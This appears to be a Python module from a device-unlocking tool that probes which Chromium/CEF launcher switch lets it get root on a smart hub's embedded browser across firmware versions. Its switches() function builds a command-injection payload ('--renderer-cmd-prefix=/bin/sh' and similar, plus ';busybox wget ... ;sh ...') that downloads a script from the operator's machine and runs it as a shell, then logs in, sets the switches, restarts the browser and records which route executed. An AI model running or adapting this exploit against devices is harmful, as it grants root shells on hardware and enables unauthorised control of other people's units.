"""Find out which way into a unit's browser works, on firmware we have not met.

The unlock gets root by making the hub's browser run a shell. CEF is told to
launch a subprocess through `/bin/sh`, and the file it is told to launch is the
switch file, so the shell reads the switch file as a script. That works on
WAE 72. On WAE 67 it does not, and the unit's own log says why:

    ERROR:service_manager_context.cc(258)]
        Attempting to run unsupported native service: /usr/bin/content_renderer.service
    ERROR:browser_gpu_channel_host_factory.cc(119)] Failed to launch GPU process.

followed by `Failed to load URL ... ERR_ABORTED`, `App status: FAIL_INTERNAL`
and `Rendering Process has terminated` - over and over, because the launcher
keeps recovering and retrying. Measured on K0005169: 54 of the first, 53 of the
last, and no renderer ever.

That is a different Chromium with a different way of starting subprocesses, and
guessing which switch it dislikes, one guess per round trip with somebody
else's unit on the other end, is not a way to work. So this tries each way in
turn and reports what the unit did with each:

  * **plain** - nothing but the debugging port. The baseline: if even this
    draws nothing, the unit's trouble is upstream of anything this tool does.
  * **subpath** - the debugging port and `--browser-subprocess-path`, with no
    launcher prefix at all. Nothing can execute through this one, so if it
    breaks rendering, the subprocess path is the switch at fault and not the
    prefix - which is the assumption this would otherwise rest on.
  * **renderer** - what the unlock uses today.
  * **gpu** - the GPU process instead. A browser with no page still starts one,
    which is why the payload sets it as well.
  * **zygote** - the zygote. On Linux it is launched directly rather than
    through the service manager, so it is the most likely of these to survive
    on a build whose service manager cannot run native services.

Each round is: set the switches, restart the browser, lend it a page, and watch
three things that cannot be confused with one another -

    the page was fetched    the browser asked this computer for the page
    the page was rendered   the page's own markers came back, so a renderer ran
    the script was fetched  the switch file executed - the way in

Nothing here writes to the flash. It changes the switch file and three settings
and puts all of them back, whatever happens.
"""
import time

from . import cli, control, dapi, discover, identify, log, syslog

PORT = 9222

# Every way of asking CEF to launch a subprocess through a shell that is worth
# trying, with what each one tells us. Ordered so the harmless ones go first.
WAYS = (
    ("plain", (),
     "nothing but the debugging port, to see what this unit does unaided"),
    ("subpath", ("--browser-subprocess-path=%(flag)s",),
     "the subprocess path with no prefix, which can execute nothing - so if "
     "this breaks it, the prefix was never the problem"),
    ("renderer", ("--renderer-cmd-prefix=/bin/sh", "--browser-subprocess-path=%(flag)s"),
     "what the unlock uses today"),
    ("gpu", ("--gpu-launcher=/bin/sh", "--browser-subprocess-path=%(flag)s"),
     "the GPU process, which exists even when nothing is drawn"),
    ("zygote", ("--zygote-cmd-prefix=/bin/sh", "--browser-subprocess-path=%(flag)s"),
     "the zygote, launched directly rather than through the service manager"),
)

# What the older firmware says when a subprocess cannot be launched. Counted
# per round, because the count is the difference between "it did not fire" and
# "it fired and took the browser down with it".
TELLS = (
    ("native service", "unsupported native service"),
    ("gpu launch failed", "Failed to launch GPU process"),
    ("renderer died", "Rendering Process has terminated"),
    ("load aborted", "ERR_ABORTED"),
    ("app failed", "FAIL_INTERNAL"),
)


def switches(way, flag, cdp_port=PORT):
    """The switch string for one way in, script and all."""
    parts = ["--remote-debugging-port=%d" % cdp_port]
    parts += [s % {"flag": flag} for s in way]
    out = " ".join(parts)
    if any("prefix" in s or "launcher" in s for s in way):
        out += (" ;busybox wget -q -O %s %%(url)s;sh %s;exec %s \"$@\";"
                % (control.SCRIPT_PATH, control.SCRIPT_PATH,
                   control.BROWSER_BINARY))
    return out


def _fits(text):
    return len(text) <= control.SWITCH_LIMIT


class Round:
    """What one way in did, in the three terms that cannot be confused."""

    def __init__(self, name, why, sent):
        self.name = name
        self.why = why
        self.sent = sent
        self.fetched_page = 0
        self.rendered = []
        self.ran_script = 0
        self.tells = {}
        self.skipped = None
        self.set_ok = False

    @property
    def tested(self):
        """Did this round actually happen? A round that did not proves nothing."""
        return self.set_ok and not self.skipped

    @property
    def verdict(self):
        if self.skipped:
            return self.skipped
        if not self.set_ok:
            return "NOT TESTED - the hub never took the switches"
        if self.ran_script:
            return "THE WAY IN - the switch file executed"
        if self.rendered:
            return "renders, but nothing executed"
        if self.fetched_page:
            return "fetched the page but never rendered it"
        if self.tells.get("renderer died"):
            return "took the browser down"
        return "nothing happened"


def run(host, passwords, seconds=75, out=None, only=None):
    """Try each way into the browser and say what the unit did with each."""
    log.step("which way into this unit's browser works")
    log.info("this changes the browser's switches and three settings, restores "
             "both at the end, and never touches the flash")

    try:
        log.info(identify.describe(discover.one(host)))
    except Exception as e:
        log.debug("could not describe %s first: %s" % (host, e))

    rounds = []
    lines = []
    with syslog.Capture(host, on_line=lines.append, loud=True) as cap:
        with control.Control(host, port=8399) as ctl:
            url = "http://%s:%d/oob" % (ctl.advertise, ctl.port)
            script = "http://%s:%d/s" % (ctl.advertise, ctl.port)
            was = _settings_now(host)
            try:
                wanted = [w.strip() for w in only.split(",")] if only else None
                for name, way, why in WAYS:
                    if wanted and name not in wanted:
                        continue
                    sent = switches(way, control.FLAG_PATH) % {"url": script}
                    r = Round(name, why, sent)
                    rounds.append(r)
                    if not _fits(sent):
                        r.skipped = ("too long for this hub (%d of %d characters)"
                                     % (len(sent), control.SWITCH_LIMIT))
                        log.warn("%s: %s" % (name, r.skipped))
                        continue
                    _one(host, ctl, passwords, r, url, lines, seconds)
            finally:
                log.step("putting this unit back")
                _restore(host, passwords, was)
    _report(rounds, host, out)
    return rounds



def _set_switches(host, passwords, text, tries=2):
    """Set the browser's switches, on a session of this round's own.

    One session for the whole probe does not last: after two or three commands
    the hub shows its prompt and stops reading, and every round after that is
    lost - measured on K0008009, where the two most interesting ways in were
    the ones that never got set. A session each costs a login and works.
    """
    for n in range(tries):
        session = None
        try:
            session, _pw = cli.login(host, passwords)
            session.run("devtools set-cmdline-switch %s" % cli.quote_arg(text),
                        total=30, require=False)
            return True
        except Exception as e:
            log.debug("setting the switches (%d of %d): %s" % (n + 1, tries, e))
        finally:
            if session is not None:
                try:
                    session.close()
                except Exception:
                    pass
        if n + 1 < tries:
            time.sleep(20)
    return False


def _one(host, ctl, passwords, r, url, lines, seconds):
    log.step("%s - %s" % (r.name, r.why))
    log.debug("switches: %s" % r.sent)
    before = (ctl.oob_fetches, ctl.script_fetches, len(ctl.page_marks), len(lines))
    r.set_ok = _set_switches(host, passwords, r.sent)
    if not r.set_ok:
        # Watch anyway: the command may have reached the hub and only the
        # read-back failed, which is how an earlier run threw away its own
        # best result as "not tested".
        log.warn("the hub would not confirm the switches, so this round is "
                 "not evidence about the unit either way")
    _draw(host, url)
    waited = 0
    while waited < seconds:
        time.sleep(5)
        waited += 5
        if ctl.script_fetches > before[1]:
            log.ok("the switch file executed - this is the way in")
            break
    r.fetched_page = ctl.oob_fetches - before[0]
    r.ran_script = ctl.script_fetches - before[1]
    r.rendered = list(ctl.page_marks[before[2]:])
    for label, needle in TELLS:
        n = sum(1 for l in lines[before[3]:] if needle in l)
        if n:
            r.tells[label] = n
    log.info("%s: %s" % (r.name, r.verdict))
    for label, n in sorted(r.tells.items()):
        log.info("    %-18s %d" % (label, n))


def _draw(host, url):
    """Point the app at the page we are lending, and restart the browser once."""
    try:
        chan = dapi.Session(host, timeout=25.0)
    except Exception as e:
        log.debug("no control channel to point the app with: %s" % e)
        return
    try:
        for name, value in (("Device.SetupCompleted", True),
                            ("Dvms.HubApp.Url", url),
                            ("Dvms.HubApp.OobUrl", url)):
            try:
                chan.set_value(name, value)
            except Exception as e:
                log.debug("%s: %s" % (name, e))
        # One restart, never a start as well: on WAE 67 they are not the same
        # call, and asking for both leaves two browsers fighting over the
        # debugging port.
        try:
            chan.call("appManager", "restartWale")
        except Exception as e:
            log.debug("appManager.restartWale: %s" % e)
    finally:
        chan.close()


def _settings_now(host):
    out = {}
    try:
        with dapi.Dapi(host, timeout=25.0) as d:
            for name in ("Device.SetupCompleted", "Dvms.HubApp.Url",
                         "Dvms.HubApp.OobUrl"):
                if d.real_name(name) is not None:
                    out[name] = d.value(name)
    except Exception as e:
        log.debug("could not read the app settings first: %s" % e)
    return out


def _restore(host, passwords, was):
    if _set_switches(host, passwords, ""):
        log.info("the browser's switches are cleared")
    else:
        log.warn("could not clear the browser's switches; any later run of any "
                 "command clears them")
    if not was:
        return
    try:
        chan = dapi.Session(host, timeout=25.0)
        try:
            for name, value in was.items():
                chan.set_value(name, "" if value is None else value)
            log.info("the app settings are back to what they were")
        finally:
            chan.close()
    except Exception as e:
        log.debug("could not put the app settings back: %s" % e)


def _report(rounds, host, out):
    log.step("what this unit does with each way in")
    for r in rounds:
        log.info("%-9s %s" % (r.name, r.verdict))
    if not any(r.tested for r in rounds):
        log.fail("not one way in was actually tried, so this run says nothing "
                 "about the unit. Do not read the lines above as findings.")
        return
    winners = [r for r in rounds if r.ran_script]
    if winners:
        log.ok("this unit can be unlocked through: %s"
               % ", ".join(r.name for r in winners))
    else:
        drew = [r for r in rounds if r.rendered]
        if not any(r.tested for r in rounds if r.name == "plain"):
            log.warn("the baseline round did not run, so there is nothing to "
                     "compare the rest against")
        if drew:
            log.warn("this unit's browser renders (%s) but no way of executing "
                     "anything worked. The unlock cannot get root on this "
                     "firmware yet." % ", ".join(r.name for r in drew))
        else:
            log.warn("this unit's browser never rendered anything, with or "
                     "without our switches - which is upstream of this tool")
    if out:
        with open(out, "w", encoding="utf-8", newline="\n") as f:
            f.write("probe of %s\n\n" % host)
            for r in rounds:
                f.write("%-9s %s\n" % (r.name, r.verdict))
                f.write("          %s\n" % r.why)
                f.write("          sent: %s\n" % r.sent)
                f.write("          page fetched %d, rendered %s, script run %d\n"
                        % (r.fetched_page, r.rendered or "no", r.ran_script))
                for label, n in sorted(r.tells.items()):
                    f.write("          %-18s %d\n" % (label, n))
                f.write("\n")
        log.ok("written to %s" % out)
